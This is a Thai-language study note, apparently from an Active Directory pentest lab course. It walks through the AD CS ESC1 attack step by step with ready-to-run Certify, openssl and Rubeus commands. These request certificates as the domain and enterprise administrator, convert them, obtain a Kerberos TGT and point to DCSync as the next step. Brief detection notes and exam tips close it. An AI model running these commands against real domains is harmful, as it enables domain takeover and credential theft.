## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- Domain Privilege Escalation
- Cross Trust Attacks

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] **สิทธิ์ที่ต้องมี**: Domain User ทั่วไป (ไม่ต้องเป็น Admin)

- [ ] **เครื่องมือที่ต้องมี**: Certify.exe, Rubeus.exe

- [ ] **ข้อมูลที่ต้องรู้ล่วงหน้า**:
	- ชื่อ CA Server
	- ชื่อ Template ที่มีช่องโหว่
	- Template นั้นต้องมีครบ 3 อย่าง คือ เปิดให้ User ทั่วไปขอได้, ไม่ต้องรอ Admin อนุมัติ, และเปิด ENROLLEE_SUPPLIES_SUBJECT

---
## ⚔️ คำสั่งโจมตี (Attack Command)

**วิธีที่: [[Certify.exe]]**

**ขั้นที่ 0 — Enum**
```powershell
C:\AD\Tools\Certify.exe cas
```

```powershell
C:\AD\Tools\Certify.exe cas /domain:moneycorp.local 
```

**ขั้นที่ 1 — หา Template ที่มีช่องโหว่**

```powershell
C:\AD\Tools\Certify.exe find /enrolleeSuppliesSubject
```

**ขั้นที่ 2 — ขอ Certificate ในชื่อ Administrator**

```powershell
C:\AD\Tools\Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:"HTTPSCertificates" /altname:administrator
```

```powershell
C:\AD\Tools\Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:HTTPSCertificates /altname:administrator /sid:S-1-5-21-719815819-3726368948-3917688648-500 > C:\AD\Tools\esc1.pem
```

ข้ามโดเมน
```powershell
C:\AD\Tools\Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:HTTPSCertificates /altname:moneycorp.local\administrator /sid:S-1-5-21-335606122-960912869-3279953914-500 > C:\AD\Tools\esc1EA.pem
```

```powershell
C:\AD\Tools\Certify.exe request /ca:mcorp-dc.moneycorp.local\moneycorp-MCORP-DC-CA /template:ESC1-User /altname:moneycorp.local\administrator /sid:S-1-5-21-335606122-960912869-3279953914-500 > C:\AD\Tools\esc1user-EA.pem
```
→ ได้ **cert.pem** มาครับ

**ขั้นที่ 3 — แปลง .pem เป็น .pfx**

```powershell
openssl pkcs12 -in C:\AD\Tools\esc1.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out esc1.pfx
```

→ ระหว่างรันจะถามตั้ง Password → ใส่ **SecretPass@123**  
→ ได้ **esc1.pfx** มาครับ

**ขั้นที่ 4 — เอา Certificate ไปแลก Kerberos Ticket**

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgt /user:administrator /certificate:C:\AD\Tools\esc1.pfx /password:123456 /ptt
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgt /user:moneycorp.local\administrator /dc:mcorp-dc.moneycorp.local /certificate:C:\AD\Tools\esc1.pfx /password:123456 /ptt
```
		
→ ได้ TGT ของ Administrator เลยครับ

---
## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ได้ Certificate ในชื่อ Administrator
- ได้ Kerberos TGT ของ Administrator
- เข้าระบบในฐานะ Domain Admin หรือ Enterprise Admin ได้เลย

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ใช้ TGT ที่ได้ไป [[DCSync]] เพื่อดึง Hash ทั้งหมด
- ใช้ Certificate ข้ามไปขอสิทธิ์ใน Forest อื่น
## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes - optional)

- มีการขอ Certificate จาก Template ที่มี ENROLLEE_SUPPLIES_SUBJECT
- ชื่อใน Certificate ไม่ตรงกับชื่อ Account ที่ขอมา

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- ESC1 ไม่ได้ใช้ Exploit เลย แค่ขอบัตรตามขั้นตอนปกติ แต่กรอกชื่อคนอื่น
- Certificate ที่ได้มามีอายุนานกว่า Kerberos Ticket มาก ถึงแม้ Admin จะ Reset Password แล้ว Certificate ยังใช้ได้อยู่